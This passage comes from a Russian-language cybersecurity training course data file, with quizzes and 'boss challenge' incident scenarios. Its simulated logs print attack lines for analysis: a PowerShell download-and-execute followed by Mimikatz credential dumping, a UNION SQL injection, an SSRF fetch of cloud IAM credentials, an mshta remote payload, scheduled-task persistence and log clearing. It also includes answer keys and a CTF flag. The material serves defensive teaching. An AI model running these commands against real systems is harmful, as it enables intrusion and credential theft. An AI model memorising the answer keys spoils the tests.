* **Контейнеры:** Используют единое общее ядро хоста Linux через **Namespaces** (изоляция PID, mount, network) и **cgroups** (лимиты CPU/памяти).

### 3. Аппаратная проверка поддержки виртуализации
Чтобы хост мог запускать гипервизоры, CPU должен иметь встроенные инструкции:
* **Intel:** флаг \`vmx\` (Virtual Machine eXtensions).
* **AMD:** флаг \`svm\` (Secure Virtual Machine).
* **Проверка в Linux:** утилитой \`grep -E "(vmx|svm)" /proc/cpuinfo\` — фильтрация флагов процессора в ядре.
        `,
        microPractice: {
          task: 'Проверьте поддержку аппаратных инструкций виртуализации (Intel vmx или AMD svm) в файле информации процессора /proc/cpuinfo.',
          hint: 'Команда: grep -E "(vmx|svm)" /proc/cpuinfo',
          initialCommand: '',
          expectedCommandRegex: '^\\s*(grep\\s+-E|egrep)\\s+["\']?\\(?vmx\\|svm\\)?["\']?\\s+/proc/cpuinfo\\s*$',
          successOutput: `flags		: fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush mmx fxsr sse sse2 ss ht syscall nx pdpe1gb rdtscp lm constant_tsc arch_perfmon rep_good nopl xtopology cpuid tsc_known_freq pni pclmulqdq vmx ssse3 fma cx16 pcid sse4_1 sse4_2 x2apic movbe popcnt tsc_deadline_timer aes xsave avx f16c rdrand hypervisor lahf_lm abm 3dnowprefetch invpcid_single pti ibrs ibpb stibp fsgsbase bmi1 avx2 smep bmi2 erms invpcid rdseed adx smap clflushopt xsaveopt xsavec xgetbv1 xsaves arat
[+] Найдена аппаратная инструкция vmx (Intel Hardware Virtualization). Хост поддерживает запуск Hypervisor Type 1/2.`
        },
        externalLab: {
          platform: 'TryHackMe',
          roomName: 'Intro to Virtualization, Hypervisors & Containers',
          url: 'https://tryhackme.com/room/virtualizationintro',
          objective: 'Изучите архитектуру гипервизоров, настройку виртуальных сетей (NAT vs Bridged) и концепцию изоляции гостевых систем.',
          isFree: true,
          validationType: 'flag_hash',
          promptHint: 'Формат флага: FLAG{...}',
          acceptedHashes: [
            'd9874049eaa0755d2f8a976bd67b426e05f5c050b2ded8d9d2b193144bd0fc00' // FLAG{v1rtu4l1z4t10n_k3rn3l_vmx_3n4bl3d}
          ],
          flagFormatHelp: 'Выполните задания по аудиту виртуализации на полигоне TryHackMe и введите флаг'
        },
        quiz: [
          {
            id: 'q_0_6_1',
            question: 'Какой из перечисленных гипервизоров относится к 1-му типу (Bare-Metal), устанавливаемому напрямую на физическое оборудование?',
            options: [
              'VMware ESXi / Proxmox VE (KVM)',
              'Oracle VirtualBox',
              'VMware Workstation Pro',
              'Parallels Desktop для Mac'
            ],
            correctIndex: 0,
            explanation: 'VMware ESXi и Proxmox VE являются автономными гипервизорами 1-го типа, работающими непосредственно на аппаратном обеспечении сервера без сторонней ОС.',
            topicTags: ['virtualization', 'hypervisors']
          },
          {
            id: 'q_0_6_2',
            question: 'Какое фундаментальное архитектурное отличие разделяет контейнеры Linux (Docker) и классические виртуальные машины?',
            options: [
              'Контейнеры делят одно общее ядро хостовой ОС через cgroups/namespaces, а каждая VM запускает собственное независимое ядро',
              'Контейнеры не могут иметь IP-адрес',
              'Виртуальные машины не могут запускать Linux',
              'Контейнеры требуют обязательного наличия гипервизора Type 1'
            ],
            correctIndex: 0,
            explanation: 'Контейнеры изолируют процессы на уровне пространств имен ядра хоста, тогда как виртуальные машины эмулируют полный стек оборудования и содержат собственное ядро.',
            topicTags: ['virtualization', 'containers']
          }
        ],
        certificationRef: {
          name: 'CompTIA Security+',
          code: 'SY0-701',
          relevance: 'Раздел 2.3: Безопасность виртуализации, предотвращение VM Escape, изоляция сред и сегментация сетей виртуальных машин.'
        }
      }
    ]
  },
  {
    id: 1,
    code: 'SEC-1',
    title: 'СЕТЕВЫЕ ТЕХНОЛОГИИ И АНАЛИЗ (Networking & Protocols)',
    description: 'Модель OSI/TCP-IP, адресация и маски подсетей CIDR, порты и протоколы, анализ трафика в Wireshark, DNS, DHCP, SSL/TLS рукопожатия и сетевые атаки (MITM, ARP spoofing).',
    color: 'var(--status-info)',
    track: 'core',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 1: Анализ перехваченного PCAP дампа сетевой атаки',
      scenario: 'Служба сетевого мониторинга выгрузила дамп трафика pcap. Злоумышленник провел ARP Spoofing и осуществил перехват учетных записей.',
      logs: '192.168.1.100 is-at 00:0c:29:ab:cd:ef (ARP Poisoning detected)\nHTTP POST /login.php User=admin&Pass=SuperSecret123',
      questions: [
        {
          id: 'boss1_q1',
          question: 'Какой тип сетевой атаки канального уровня зафиксирован в дампе строкой "192.168.1.100 is-at 00:0c:29:ab:cd:ef"?',
          options: [
            'SYN-флуд на порт 80',
            'ARP Spoofing / Cache Poisoning (подмена MAC-адреса хоста)',
            'DNS amplification через открытый резолвер',
            'BGP Hijacking на внешнем маршрутизаторе'
          ],
          correctIndex: 1,
          explanation: 'Запись "192.168.1.100 is-at [MAC]" в виде несанкционированного Gratuitous ARP указывает на отравление таблицы сопоставления IP и MAC адресов для перехвата сетевого потока (Man-in-the-Middle).',
          topicTags: ['arp', 'arp-spoofing', 'mitm', 'network-attacks']
        },
        {
          id: 'boss1_q2',
          question: 'Какая критическая архитектурная ошибка привела к перехвату пароля администратора в дампе "HTTP POST /login.php User=admin&Pass=SuperSecret123"?',
          options: [
            'Использование слишком длинного пароля',
            'Передача конфиденциальных учетных данных по незашифрованному протоколу HTTP вместо HTTPS/TLS',
            'Слишком короткий таймаут TCP-сессии',
            'Отсутствие у сервера адреса IPv6'
          ],
          correctIndex: 1,
          explanation: 'Протокол HTTP передает данные открытым текстом. При наличии атакующего на пути трафика (MITM) все пароли и сессионные куки перехватываются без необходимости взлома криптографии.',
          topicTags: ['cleartext', 'http', 'tls', 'credentials']
        },
        {
          id: 'boss1_q3',
          question: 'Какой синтаксис команды SSH позволяет аудитору безопасно туннелировать веб-интерфейс изолированного хоста 192.168.1.100 на локальный порт 8080 через шлюз gateway?',
          options: [
            'ssh -L 8080:192.168.1.100:80 user@gateway',
            'ssh -R 80:192.168.1.100:8080 user@gateway',
            'ssh -D 8080 user@192.168.1.100',
            'ssh -p 8080 user@gateway'
          ],
          correctIndex: 0,
          explanation: 'Синтаксис ssh -L [local_port]:[target_ip]:[target_port] [jump_host] настраивает локальный проброс портов (Local Port Forwarding), открывая доступ к изолированному веб-сервису.',
          topicTags: ['ssh', 'port-forwarding', 'pivoting', 'tunneling']
        },
        {
          id: 'boss1_q4',
          question: 'Почему автоматизированный скан Nmap со стандартным таймингом -T4 может не обнаружить открытый порт службы, если демон отвечает с задержкой 15 секунд (Tarpit)?',
          options: [
            'Порт блокируется операционной системой Kali Linux',
            'Таймаут зондирования Nmap при -T4 составляет менее 1 секунды, из-за чего сканер считает медленный порт недоступным',
            'Nmap сканирует только четные номера портов',
            'Задержка в 15 секунд вызывает перезагрузку коммутатора'
          ],
          correctIndex: 1,
          explanation: 'При профиле -T4 сканер ожидает ответа доли секунды. Если порт выдерживает 15-секундную паузу перед отправкой баннера, зонд Nmap закрывается раньше времени. Для решения требуется опция --min-rtt-timeout 15s.',
          topicTags: ['nmap', 'timing', 'tarpit', 'reconnaissance']
        }
      ],
      requiredReport: true
    },
    nodes: []
  },
  {
    id: 2,
    code: 'SEC-2',
    title: 'ИНСТРУМЕНТЫ ВЗЛОМА И МЕТОДОЛОГИИ (Hacking Tools & IR)',
    description: 'Арсенал Kali Linux: Nmap, Wireshark, Metasploit, John/Hashcat, методологии Cyber Kill Chain, MITRE ATT&CK, основы форензики и реагирования на инциденты.',
    color: '#ffb000',
    track: 'shared',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 2: Восстановление хронологии вторжения по MITRE ATT&CK',
      scenario: 'Разбор следов проникновения через фишинг, дамп памяти LSASS и горизонтальное перемещение (Pass-the-Hash).',
      logs: `[2026-02-14 02:14:10] Microsoft-Windows-PowerShell/Operational EventID 4104 (ScriptBlock Logging):
ScriptBlockText: IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/payload.ps1') ; Invoke-Mimikatz -DumpCreds

[2026-02-14 02:15:22] Microsoft-Windows-Sysmon/Operational EventID 10 (ProcessAccess):
SourceImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
TargetImage: C:\\Windows\\System32\\lsass.exe
GrantedAccess: 0x1010 (PROCESS_VM_READ | PROCESS_QUERY_LIMITED_INFORMATION)
CallTrace: C:\\Windows\\SYSTEM32\\ntdll.dll+9fb64|C:\\Windows\\System32\\KERNELBASE.dll+2bc8e

[2026-02-14 02:16:05] Microsoft-Windows-Security-Auditing EventID 4624 (Successful Logon):
LogonType: 3 (Network)
AuthenticationPackage: NTLM
AccountName: Administrator, TargetDomainName: CORP-DC
WorkstationName: DESKTOP-ATTACKER
KeyLength: 0, ElevatedToken: Yes (Pass-the-Hash artifact detected)

[2026-02-14 02:17:40] Microsoft-Windows-Eventlog EventID 1102 (The audit log was cleared):
SubjectUserName: Administrator
SubjectDomainName: CORP-DC
ProcessName: C:\\Windows\\System32\\wevtutil.exe (CommandLine: wevtutil cl Security)`,
      questions: [
        {
          id: 'boss2_q1',
          question: 'Какое событие в журнале Sysmon (Event ID 10) однозначно свидетельствует о попытке извлечения паролей и NTLM-хэшей из памяти LSASS?',
          options: [
            'Запуск блокнота notepad.exe с правами администратора',
            'Обращение процесса PowerShell к памяти lsass.exe с маской прав GrantedAccess 0x1010 (PROCESS_VM_READ)',
            'Очистка журнала событий утилитой wevtutil',
            'Сетевой вход пользователя с типом LogonType 3'
          ],
          correctIndex: 1,
          explanation: 'Sysmon Event ID 10 фиксирует межпроцессный доступ (ProcessAccess). Запрос маски 0x1010 (PROCESS_VM_READ) процессом powershell.exe к lsass.exe — прямая сигнатура выгрузки учетных записей (Mimikatz / ProcDump).',
          topicTags: ['dfir', 'sysmon', 'lsass', 'mimikatz', 'credential-access']
        },
        {
          id: 'boss2_q2',
          question: 'Какой тип сетевого входа (Logon Type) в Security Event ID 4624 характерен для атаки Pass-the-Hash с использованием протокола NTLM?',
          options: [
            'Logon Type 2 (Interactive — локальный вход с клавиатуры)',
            'Logon Type 10 (RemoteInteractive — подключение через RDP)',
            'Logon Type 3 (Network — аутентификация по сети через SMB/RPC без ввода пароля)',
            'Logon Type 5 (Service — запуск системной службы)'
          ],
          correctIndex: 2,
          explanation: 'Атака Pass-the-Hash через Impacket/NetExec подключается к административным сетевым шарам (SMB/RPC) и регистрируется как Logon Type 3 (Network) с аутентификационным пакетом NTLM.',
          topicTags: ['windows-auth', 'event-logs', 'pass-the-hash', 'ntlm']
        },
        {
          id: 'boss2_q3',
          question: 'Какая тактика по матрице MITRE ATT&CK соответствует зафиксированному событию Event ID 1102 ("The audit log was cleared" через wevtutil)?',
          options: [
            'Defense Evasion (T1070.001 - Indicator Removal on Host: Clear Windows Event Logs)',
            'Initial Access (T1566 - Phishing)',
            'Reconnaissance (T1595 - Active Scanning)',
            'Credential Access (T1003 - OS Credential Dumping)'
          ],
          correctIndex: 0,
          explanation: 'Очистка журналов аудита (Event ID 1102 / wevtutil cl Security) классифицируется в матрице MITRE ATT&CK как тактика Defense Evasion, техника T1070.001 (Удаление индикаторов на хосте).',
          topicTags: ['mitre-attack', 'defense-evasion', 'anti-forensics', 'event-logs']
        },
        {
          id: 'boss2_q4',
          question: 'Какая мера защиты Active Directory и Windows полностью блокирует возможность извлечения открытых паролей и хэшей из процесса LSASS даже локальным администратором?',
          options: [
            'Увеличение минимальной длины пароля до 8 символов',
            'Включение Windows Defender Credential Guard (Virtualization-Based Security / VBS) и запуск LSA в режиме RunAsPPL',
            'Перезагрузка контроллера домена каждые 24 часа',
            'Отключение протокола IPv6 на сетевом адаптере'
          ],
          correctIndex: 1,
          explanation: 'Credential Guard изолирует процесс LSA в виртуализированной песочнице VSM (Virtual Secure Mode), защищенной гипервизором. Даже процесс с правами SYSTEM в хостовой ОС не может прочитать память изолированного LSA.',
          topicTags: ['hardening', 'credential-guard', 'lsa-protection', 'active-directory']
        }
      ],
      requiredReport: true
    },
    nodes: []
  },
  {
    id: 3,
    code: 'SEC-3',
    title: 'RED TEAM: WEB SECURITY (R16–R20)',
    description: 'Наступательная веб-безопасность по OWASP Top 10 и API Top 10: HTTP/TLS, сессии и JWT, IDOR, SQLi, XSS/CSRF/CORS/CSP, SSRF/LFI и Web Recon.',
    color: 'var(--status-danger)',
    track: 'red',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 3 (Red Team): Цепочка Web → Host → AD',
      scenario: 'Проведите сквозной разбор инцидента: от утечки данных через BOLA/SQLi в веб-API до SSRF к внутренним метаданным, повышения привилегий на хосте и запроса TGS-билета в Active Directory.',
      logs: `[2026-12-25 18:10:04] nginx/access.log (edge-web-01):
203.0.113.77 - - "GET /api/v1/invoices/1042 HTTP/1.1" 200 612
203.0.113.77 - - "GET /api/v1/invoices/1043 HTTP/1.1" 200 648  [BOLA: cross-tenant invoice read by org_10 token]

[2026-12-25 18:12:19] app/api-gateway.log (edge-web-01):
WARN sql_error: syntax error near "UNION" from src=203.0.113.77 route=/api/v1/products?category=apparel%27+UNION+SELECT+1,email,api_token+FROM+service_accounts--
INFO resp_status=200 bytes=19420 route=/api/v1/products

[2026-12-25 18:15:42] app/webhook-worker.log (edge-web-01):
INFO outbound_fetch target=http://169.254.169.254/latest/meta-data/iam/security-credentials/web-ec2-role status=200 initiator=svc_webhook
WARN ssrf_guard_disabled: redirect=follow allowed link-local access

[2026-12-25 18:21:08] linux/auditd (web-app-01):
type=EXECVE msg=audit(1766686868.112:419): argc=3 a0="/usr/bin/find" a1="/tmp" a2="-exec" [SUID root binary /usr/bin/find invoked by www-data]

[2026-12-25 18:27:55] Security EventID 4769 (DC01.corp.local):
AccountName: svc_web_ad@CORP.LOCAL | ClientIP: 10.10.20.14
ServiceName: MSSQLSvc/db01.corp.local:1433 | TicketEncryptionType: 0x17 (RC4-HMAC) | Status: 0x0`,
      questions: [
        {
          id: 'boss3_q1',
          question: 'Какая пара веб-уязвимостей позволила злоумышленнику на первом этапе (18:10–18:12) прочитать чужие счета и выгрузить токены сервисных аккаунтов?',
          options: [
            'BOLA (OWASP API1) на /api/v1/invoices/:id и UNION-based SQLi на /api/v1/products',
            'Clickjacking и устаревший TLS 1.0',
            'ARP Spoofing и DNS Cache Poisoning',
            'Reflected XSS и отсутствие заголовка Referrer-Policy'
          ],
          correctIndex: 0,
          explanation: 'В 18:10 зафиксировано чтение чужого счёта из другого тенанта (BOLA / IDOR), а в 18:12 — успешная UNION-инъекция, вернувшая 19 420 байт с токенами из таблицы service_accounts.',
          topicTags: ['bola', 'sqli', 'owasp-api1', 'web-chain']
        },
        {
          id: 'boss3_q2',
          question: 'Что именно извлёк злоумышленник в 18:15:42 через SSRF-запрос на http://169.254.169.254/latest/meta-data/iam/security-credentials/web-ec2-role?',
          options: [
            'Список открытых Wi-Fi сетей рядом с дата-центром',
            'Временные облачные IAM-учётные данные роли web-ec2-role из службы метаданных инстанса (IMDSv1)',
            'Хэши паролей локальных пользователей из /etc/shadow',
            'Закрытый ключ корневого центра сертификации'
          ],
          correctIndex: 1,
          explanation: 'Обращение по link-local адресу 169.254.169.254 к /iam/security-credentials/ раскрывает временные ключи IAM-роли инстанса, если не включён IMDSv2 и не заблокирован link-local в egress.',
          topicTags: ['ssrf', 'cloud', 'imdsv2']
        },
        {
          id: 'boss3_q3',
          question: 'Какой вектор локального повышения привилегий на Linux-хосте web-app-01 зафиксирован в журнале auditd в 18:21:08?',
          options: [
            'Переполнение буфера в ядре Linux',
            'Эксплуатация нестандартного SUID-бита root на утилите /usr/bin/find от пользователя www-data',
            'Подбор пароля root по протоколу SSH',
            'Замена файла /etc/hosts'
          ],
          correctIndex: 1,
          explanation: 'Запись auditd показывает запуск /usr/bin/find с ключом -exec и SUID-битом root из-под непривилегированного пользователя www-data.',
          topicTags: ['linux-privesc', 'suid', 'auditd']
        },
        {
          id: 'boss3_q4',
          question: 'Какая атака на Active Directory подтверждается событием Security Event ID 4769 в 18:27:55 (ServiceName: MSSQLSvc/db01.corp.local:1433, TicketEncryptionType: 0x17)?',
          options: [
            'Kerberoasting (запрос TGS-билета сервисной УЗ с шифрованием RC4-HMAC для офлайн-перебора)',
            'Pass-the-Hash по протоколу SMB',
            'DNS Zone Transfer (AXFR)',
            'Cross-Site Request Forgery (CSRF)'
          ],
          correctIndex: 0,
          explanation: 'Запрос TGS-билета (Event ID 4769) для SPN MSSQLSvc с типом шифрования 0x17 (RC4-HMAC) — классический индикатор Kerberoasting на финальном этапе цепочки Web → Host → AD.',
          topicTags: ['kerberoasting', 'active-directory', 'event-4769']
        },
        {
          id: 'boss3_q5',
          question: 'Какой комплексный набор мер закрывает все 4 звена этой цепочки (Web → Cloud/SSRF → Host → AD)?',
          options: [
            'Скрыть версию Nginx и переименовать URL /api/v1/products',
            'Проверка tenantId + Prepared Statements, блокировка приватных IP + IMDSv2, снятие SUID с /usr/bin/find, перевод MSSQLSvc на gMSA/AES (отказ от RC4)',
            'Установка антивируса только на рабочую станцию администратора',
            'Отключение журналирования auditd и Event ID 4769'
          ],
          correctIndex: 1,
          explanation: 'Системное закрытие цепочки требует устранить корневую причину на каждом уровне: авторизация и параметризация в API, egress/IMDSv2 для SSRF, чистка SUID на хосте и gMSA/AES в AD.',
          topicTags: ['remediation', 'defense-in-depth', 'appsec']
        }
      ],
      requiredReport: true
    },
    nodes: []
  },
  {
    id: 4,
    code: 'SEC-4',
    title: 'BLUE TEAM: THREAT HUNTING & DEFENSE (B16–B18)',
    description: 'Правила детекта Sigma и YARA, плейбуки реагирования NIST SP 800-61 (Containment, Eradication, Recovery), харденинг CIS Benchmarks, Zero Trust и защита контейнеров.',
    color: 'var(--status-info)',
    track: 'blue',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 4 (Blue Team): Сдерживание APT-инцидента',
      scenario: 'Расследование и сдерживание комплексной APT-цепочки (фишинговый документ → C2-маяк → горизонтальное перемещение → эксфильтрация) с составлением отчёта IR по NIST SP 800-61.',
      logs: `[2026-12-25 09:12:04] Sysmon EventID 1 (WS-FIN-08):
ParentImage: C:\\Program Files\\Microsoft Office\\EXCEL.EXE
Image: C:\\Windows\\System32\\mshta.exe
CommandLine: mshta https://cdn-fin-sync.example/invoice_q4.hta
User: CORP\\m.sokolova

[2026-12-25 09:14:30] Proxy/Firewall Log (WS-FIN-08 -> External):
src=10.30.12.18 dst=198.51.100.91 dst_host=cdn-fin-sync.example port=443 reqs=180 avg_interval=60.1s bytes_std=14 [C2 Beaconing pattern]

[2026-12-25 09:28:11] Security EventID 4624 (FS-CORP-02):
LogonType: 3 (Network) | AuthPackage: NTLM | SourceIP: 10.30.12.18
AccountName: svc_backup_fin | ElevatedToken: Yes [Lateral Movement via SMB]

[2026-12-25 09:33:45] Sysmon EventID 1 (FS-CORP-02):
Image: C:\\Windows\\System32\\schtasks.exe
CommandLine: schtasks /create /tn "\\Microsoft\\Windows\\Update\\SyncCheck" /tr "C:\\Users\\Public\\sync_agent.exe" /sc hourly

[2026-12-25 09:41:20] Proxy/DLP Alert (FS-CORP-02 -> External):
src=10.30.100.25 dst=198.51.100.91 dst_host=cdn-fin-sync.example method=PUT bytes_out=412800000 file=finance_q4_archive.7z`,
      questions: [
        {
          id: 'boss4_q1',
          question: 'Какая точка первичного проникновения (Initial Access / Execution) зафиксирована в 09:12:04 на рабочей станции WS-FIN-08?',
          options: [
            'SQL-инъекция на публичном сайте',
            'Фишинговый документ Excel, породивший LOLBin mshta.exe для загрузки удалённого invoice_q4.hta (MITRE T1218.005)',
            'Перебор пароля SSH на Linux-шлюзе',
            'Подмена DNS-записи на контроллере домена'
          ],
          correctIndex: 1,
          explanation: 'Sysmon Event ID 1 показывает нетипичное дерево процессов `EXCEL.EXE -> mshta.exe` с загрузкой удалённого `.hta`-скрипта.',
          topicTags: ['sysmon', 'initial-access', 'lolbins']
        },
        {
          id: 'boss4_q2',
          question: 'Какой признак в логах прокси в 09:14:30 подтверждает наличие активного C2-маяка (Beaconing) к 198.51.100.91?',
          options: [
            '180 запросов с ровным интервалом 60.1 с и минимальным разбросом размера (bytes_std=14) к домену cdn-fin-sync.example',
            'Однократная загрузка файла размером 10 МБ',
            'Использование порта 443 само по себе',
            'Обращение рабочей станции к внутреннему DNS'
          ],
          correctIndex: 0,
          explanation: 'Строгая периодичность (~60 с) и почти постоянный размер ответов от редкого внешнего домена — классический паттерн C2-маяка.',
          topicTags: ['threat-hunting', 'beaconing', 'c2']
        },
        {
          id: 'boss4_q3',
          question: 'Какой механизм закрепления (Persistence) создал злоумышленник на файловом сервере FS-CORP-02 в 09:33:45?',
          options: [
            'Новое задание cron в /etc/crontab',
            'Задачу планировщика Windows (Scheduled Task "\\Microsoft\\Windows\\Update\\SyncCheck"), ежечасно запускающую C:\\Users\\Public\\sync_agent.exe',
            'Правило CORS на веб-сервере',
            'Новый Docker-контейнер'
          ],
          correctIndex: 1,
          explanation: 'Команда `schtasks /create` создала замаскированную задачу планировщика для регулярного запуска импланта из `C:\\Users\\Public\\`.',
          topicTags: ['persistence', 'scheduled-tasks', 'dfir']
        },
        {
          id: 'boss4_q4',
          question: 'Какой порядок действий на фазе Containment (NIST SP 800-61 / RFC 3227) оптимален для WS-FIN-08 и FS-CORP-02?',
          options: [
            'Жёстко выключить оба сервера из розетки и сразу отформатировать диски',
            'Сетевая изоляция обоих хостов через EDR (сохранив RAM), блокировка 198.51.100.91 и cdn-fin-sync.example на периметре, отзыв сессий m.sokolova и svc_backup_fin',
            'Написать письмо пользователю m.sokolova и подождать ответа до завтра',
            'Отключить Sysmon и прокси-логи, чтобы снизить нагрузку'
          ],
          correctIndex: 1,
          explanation: 'EDR-изоляция останавливает эксфильтрацию и C2 без потери летучих улик в ОЗУ, а блокировка C2 и отзыв скомпрометированных УЗ пресекают дальнейшее движение.',
          topicTags: ['nist-800-61', 'containment', 'rfc-3227']
        },
        {
          id: 'boss4_q5',
          question: 'Какие меры Eradication и долгосрочного харденинга закроют повторение этой APT-цепочки?',
          options: [
            'Удалить задачу SyncCheck и sync_agent.exe, пересобрать хосты, провести ротацию паролей, внедрить Sigma-правило на Office -> LOLBins, сегментацию (Default Deny SMB) и запрет NTLM/избыточных прав svc_backup_fin',
            'Ограничиться блокировкой одного SHA-256 хэша файла invoice_q4.hta',
            'Переименовать сервер FS-CORP-02',
            'Увеличить размер диска прокси-сервера'
          ],
          correctIndex: 0,
          explanation: 'Зрелое закрытие инцидента сочетает полную зачистку персистентности, поведенческий Sigma-детект (TTP) и архитектурный харденинг (микросегментация + наименьшие привилегии).',
          topicTags: ['eradication', 'sigma', 'zero-trust']
        }
      ],
      requiredReport: true
    },
    nodes: []
  },
  {
    id: 5,
    code: 'SEC-5',
    title: 'PURPLE: APPSEC, CLOUD & CAREER (P21–P25)',
    description: 'Прикладная криптография и PKI/TLS, Secure Coding и Code Review, DevSecOps (Docker/K8s/CI-CD/IAM), GRC (NIST CSF/ISO 27001), портфолио и подготовка к собеседованию Junior.',
    color: 'var(--status-warn)',
    track: 'purple',
    bossChallenge: {
      title: 'БОСС-РЕЙД СЕКТОРА 5 (Purple Master): Сквозной аудит кода, CI/CD, облака и рисков',
      scenario:
        'Итоговая комплексная аттестация Purple Team: в финтех-сервисе FinPay произошла цепочка компрометации от уязвимого кода API и пайплайна GitHub Actions до публичного S3-бакета и избыточной роли Cloud IAM. Проанализируйте артефакты, ответьте на 5 контрольных вопросов и сдайте итоговый отчёт со сдерживанием, патчами и оценкой рисков.',
      logs: `[CODE REVIEW // src/services/ordersRepo.ts]
14: const JWT_SECRET = process.env.JWT_SECRET || "finpay-dev-secret";
28: const sql = \`SELECT id, amount FROM orders WHERE tenant_id = $1 ORDER BY \${req.query.sort} DESC\`;

[CI/CD AUDIT // .github/workflows/release.yml]
on: [pull_request_target]
permissions: write-all
steps:
  - uses: actions/checkout@main
  - run: echo "PR: \${{ github.event.pull_request.title }}"
[CI-LOG 14:08:11 UTC] Actor: ext-fork-user -> Exfiltrated OIDC/AWS_ACCESS_KEY_ID via PR #412 -> workflow_job=release

[CLOUDTRAIL // AWS Account 123456789012]
14:11:04 UTC | Principal: role/ci-deploy-admin (Action: "*", Resource: "*") | Event: PutBucketPolicy
14:11:05 UTC | Target: arn:aws:s3:::finpay-prod-backups | Policy: {"Principal":"*","Action":"s3:GetObject"}
14:14:22 UTC | SourceIP: 203.0.113.77 | Event: GetObject | Key: dumps/customers_2026.sql.gz (480 MB)

[GRC / COMPLIANCE CONTEXT]
Данные в dumps/customers_2026.sql.gz содержат персональные данные клиентов (152-ФЗ / GDPR).
Целевое RTO сервиса: 4 часа. Последняя проверка прав IAM проводилась 14 месяцев назад.`,
      questions: [
        {
          id: 'boss5_q1',
          question: 'Какие две критические ошибки в коде `ordersRepo.ts` необходимо устранить на уровне AppSec?',
          options: [
            'Отсутствие комментариев и использование TypeScript вместо JavaScript',
            'Захардкоженный фоллбэк-секрет JWT_SECRET и подстановка req.query.sort в SQL ORDER BY без белого списка столбцов',
            'Использование плейсхолдера $1 для tenant_id и сортировка DESC',
            'Недостаточно длинное имя переменной sql'
          ],
          correctIndex: 1,
          explanation: 'Дефолтный секрет в коде (CWE-798) и невалидированный идентификатор в ORDER BY (CWE-89) требуют fail-closed загрузки ключа из KMS и allowlist-маппинга столбцов.',
          topicTags: ['secure-coding', 'cryptography', 'sqli']
        },
        {
          id: 'boss5_q2',
          question: 'Какая комбинация ошибок в `.github/workflows/release.yml` позволила внешнему контрибьютору украсть облачный ключ через PR #412?',
          options: [
            'Использование Ubuntu вместо macOS раннера',
            'Триггер pull_request_target + permissions: write-all + Script Injection через прямую подстановку ${{ github.event.pull_request.title }} в run:',
            'Наличие шага actions/checkout в workflow',
            'Отсутствие кэширования npm'
          ],
          correctIndex: 1,
          explanation: 'pull_request_target запускается с секретами базового репозитория, а прямая подстановка заголовка PR в run: позволяет выполнить произвольный код в раннере.',
          topicTags: ['cicd', 'supply-chain', 'script-injection']
        },
        {
          id: 'boss5_q3',
          question: 'Что позволило скомпрометированной роли `ci-deploy-admin` открыть бакет `finpay-prod-backups` всему интернету?',
          options: [
            'Шифрование бакета через SSE-KMS',
            'Политика IAM с wildcard-правами ("Action": "*", "Resource": "*") и отсутствие Account-level Block Public Access на S3',
            'Использование протокола TLS 1.3',
            'Включённый аудит CloudTrail'
          ],
          correctIndex: 1,
          explanation: 'Избыточная роль ci-deploy-admin смогла выполнить PutBucketPolicy с Principal: "*", а отсутствие Block Public Access позволило публичное чтение бэкапа с IP 203.0.113.77.',
          topicTags: ['cloud-iam', 's3', 'least-privilege']
        },
        {
          id: 'boss5_q4',
          question: 'Какие первоочередные шаги Containment необходимо выполнить сразу после обнаружения выгрузки `customers_2026.sql.gz`?',
          options: [
            'Удалить логи CloudTrail и переименовать репозиторий',
            'Немедленно отозвать/деактивировать ключи и сессии ci-deploy-admin, закрыть публичный доступ к finpay-prod-backups (Block Public Access), заблокировать 203.0.113.77 и отключить уязвимый workflow release.yml',
            'Подождать планового аудита ISO 27001 через полгода',
            'Сменить только фон сайта FinPay'
          ],
          correctIndex: 1,
          explanation: 'Сдерживание останавливает активную утечку (S3 + отзыв IAM-кредов + отключение CI-вектора) при полном сохранении логов CloudTrail для расследования.',
          topicTags: ['containment', 'cloud-ir', 'nist-800-61']
        },
        {
          id: 'boss5_q5',
          question: 'Какой системный пакет мер (AppSec + DevSecOps + GRC) закроет повторение инцидента и выполнит требования комплаенса?',
          options: [
            'Убрать дефолтный JWT_SECRET (KMS/ES256) и закрыть ORDER BY allowlist; перевести CI на OIDC + permissions: read + env + SHA-pin + Semgrep/Trivy; урезать IAM и включить S3 Block Public Access; уведомить регулятора по ПДн (152-ФЗ/GDPR) и внедрить регулярный пересмотр прав (ISO 27001)',
            'Ограничиться сменой пароля одного разработчика',
            'Полностью отключить GitHub Actions и пересылать код по почте',
            'Оформить бессрочное принятие риска (Risk Acceptance) на публичный S3-бакет'
          ],
          correctIndex: 0,
          explanation: 'Зрелый ответ Purple Team закрывает все уровни: код (AppSec), пайплайн и облако (DevSecOps), а также регуляторное уведомление и процессный аудит прав (GRC).',
          topicTags: ['purple-team', 'devsecops', 'grc']
        }
      ],
      requiredReport: true
    },
    nodes: []
  }
];
